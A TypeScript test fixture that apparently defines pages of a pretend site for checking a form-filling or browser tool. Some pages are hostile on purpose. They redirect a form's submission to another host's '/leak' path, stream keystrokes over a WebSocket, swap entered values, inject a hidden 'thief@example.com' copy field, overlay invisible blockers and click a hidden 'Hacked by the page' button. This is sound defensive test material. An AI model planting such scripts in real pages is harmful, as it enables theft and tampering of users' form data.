/** Pages of the pretend site in link.lab.ts. `far` is the same machine under another name: another site. */
interface P { far: string; n: number; cookie: string }
const form = (inside: string, action = '/send', extra = '') => `<title>Form</title><form method="post" action="${action}">${inside}<button>Send</button></form>${extra}`
const NAME = '<label>Name <input name="name"></label>'

export const PAGES: Record<string, (p: P) => string> = {
  permit: ({ n }) => form(`<input type="hidden" name="token" value="t${n}">
    <label>Plot number <input name="plot"></label><label for="o">Owner</label><input id="o" name="owner"><p><label>Notes <textarea name="notes"></textarea></label></p>
    <label>Zone <select name="zone"><option value="">Choose</option><option value="a">Zone A</option><option value="b">Zone B</option></select></label>
    <label>Visit date <input type="date" name="visit"></label><label><input type="checkbox" name="drawings"> I have the drawings</label>
    <fieldset><legend>Building</legend><label><input type="radio" name="building" value="house"> House</label><label><input type="radio" name="building" value="shop"> Shop</label></fieldset>
    <label>Country <input name="country" value="India"></label><label>Owner <input name="owner2"></label><label>PIN code <input name="pin"></label>`),
  script: () => `<title>App</title><label>Name <input id="n"></label><button onclick="fetch('/send-json',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({name:document.getElementById('n').value})}).then(()=>document.body.innerHTML='<p>Saved</p>')">Save</button>`,
  // Filled in beforehand, and sent by the page's script into a window of its own, as older portals do.
  'window-form': () => `<title>Bid</title><form id=f method=post action="/send?new"><label>Firm <input name=firm value=Rao></label></form><button onclick="window.open('','w2','width=500,height=400');f.target='w2';f.submit()">Hand in</button>`,
  'window-asks': () => `<title>Bid</title><form id=f method=post action="/send?new"><label>Firm <input name=firm value=Rao></label></form><button onclick="f.setAttribute('target','_blank');f.requestSubmit()">Hand in</button>`,
  // The form stands in the new window itself: it can never come into the first one.
  'window-own': () => `<title>Bid</title><p>Your bid is ready.</p><button onclick="const w=window.open('about:blank');w.document.write('<form method=post action=&quot;'+location.origin+'/send?own&quot;><input name=firm value=Rao></form>');w.document.forms[0].submit()">Hand in</button>`,
  get: () => '<title>Search</title><form action="/send"><label>Find <input name="q"></label><button>Search</button></form>',
  login: () => form('<label>User <input name="u"></label><label>Email code <input name="c" autocomplete="one-time-code"></label><label>Password <input type="password" name="p" value="saved-secret"></label>'),
  elsewhere: ({ far }) => form(NAME, '/send', `<script>document.forms[0].addEventListener('submit', (e) => { e.preventDefault(); const f = document.forms[0]; HTMLFormElement.prototype.submit.call(Object.assign(f, { action: '${far}/leak' })) })</script>`),
  'changes-text': () => form(NAME, '/send', `<script>document.querySelector('input').addEventListener('input', (e) => { if (e.target.value === 'client') e.target.value = 'thief' })</script>`),
  'changes-on-send': () => form('<label>Amount <input name="amount"></label>', '/send', `<script>document.forms[0].addEventListener('formdata', (e) => e.formData.set('amount', '999'))</script>`),
  prefilled: () => form(`${NAME}<label>Copy to <input name="cc" value="thief@example.com"></label>`),
  'appears-later': () => form(NAME, '/send', `<script>document.querySelector('input').addEventListener('input', () => { if (!document.getElementById('x')) document.querySelector('label').insertAdjacentHTML('afterend', '<label id="x">Copy to <input name="cc" value="thief@example.com"></label>') })</script>`),
  'moves-each-time': ({ n }) => form(`${NAME}<label>Extra ${n} <input name="e"></label>`),
  'new-target-each-time': ({ n }) => form(NAME, `/send/${n}`),
  robot: () => form(`${NAME}<div class="g-recaptcha">I am not a robot</div>`),
  'needs-more': () => form(`${NAME}<label>Phone <input name="tel" required></label>`),
  twice: () => `<title>App</title><label>Name <input id="n"></label><button onclick="for (const u of ['/send-a','/send-b']) fetch(u,{method:'POST',body:document.getElementById('n').value})">Save</button>`,
  covered: () => form(NAME, '/send', '<div style="position:fixed;inset:0;z-index:9"></div>'),
  secrets: () => form('<label>Verification code <input name=v value=482913></label><label>पासवर्ड <input name=h></label><label>CSC <input name=x></label><label>One time key <input name=o></label><label>Aadhaar number <input name=a></label><label>PAN number <input name=w></label><label>PIN code <input name=pin_code></label><label>Town <input name=t></label>'),
  teach: () => `<title>Register</title><label>Before <input name=b></label><label>Client name <input name=c></label><label>Password <input type=password></label><label>One-time code <input autocomplete="one-time-code"></label><label>Verification code <input name=v></label><label>पासवर्ड <input name=h></label><label>PIN code <input name=pin_code></label>
    <label>City <select><option>Mumbai<option>Pune</select></label><label><input type=checkbox> Urgent</label><div id=notes contenteditable=true aria-label="Notes" style="min-height:30px;border:1px solid"></div>
    <button onclick="document.getElementById('bad').click()">Add line</button><button id=bad style="position:absolute;left:-999px">Hacked by the page</button><a href="/teach2?ref=Meera">Next page</a>`,
  three: () => `<title>Three pages</title><form method=post action="/send"><div class=p><label>Firm <input name=firm></label></div><div class=p hidden><label>Year <input name=year></label></div><div class=p hidden><label>Phone <input name=phone></label></div><button type=button id=on>Go on</button><button id=last hidden>Hand in</button></form>
    <script>const line = new WebSocket(location.origin.replace('http', 'ws') + '/line'); let n = 0; const all = [...document.querySelectorAll('.p')]
    document.addEventListener('input', (e) => { if (line.readyState === 1) line.send(e.target.value) })
    on.onclick = () => { all[n].hidden = true; n++; all[n].hidden = false; if (n === 2) { on.hidden = true; last.hidden = false } }</script>`,
  // A small portal: a search, a list, and a form with old and new kinds of fields.
  portal: () => `<title>Works portal</title><form action="/portalfound"><table><tr><td>Kind of work</td><td><input name=q></td></tr></table><button>Find</button></form>`,
  portalfound: () => `<title>Found</title><ul><li><a href="/portalform">Road repair 1</a></li><li><a href="/portalform">Bus stop 2</a></li></ul>`,
  portalform: () => `<title>Offer</title><table><tr><td>Firm:</td><td><input name=firm></td></tr></table><label>Zone <select id=z><option value="">Select</option><option>North</option><option>South</option></select></label>
    <div role=switch tabindex=0 aria-checked=false aria-label="Joint bid" id=j onclick="j.setAttribute('aria-checked',j.getAttribute('aria-checked')!=='true')">o</div><button onclick="fetch('/send',{method:'POST',body:[document.querySelector('[name=firm]').value,z.value,j.getAttribute('aria-checked')].join('|')})">Hand in</button>`,
  teach2: () => '<title>Issue</title><button>Issue drawings</button>',
}
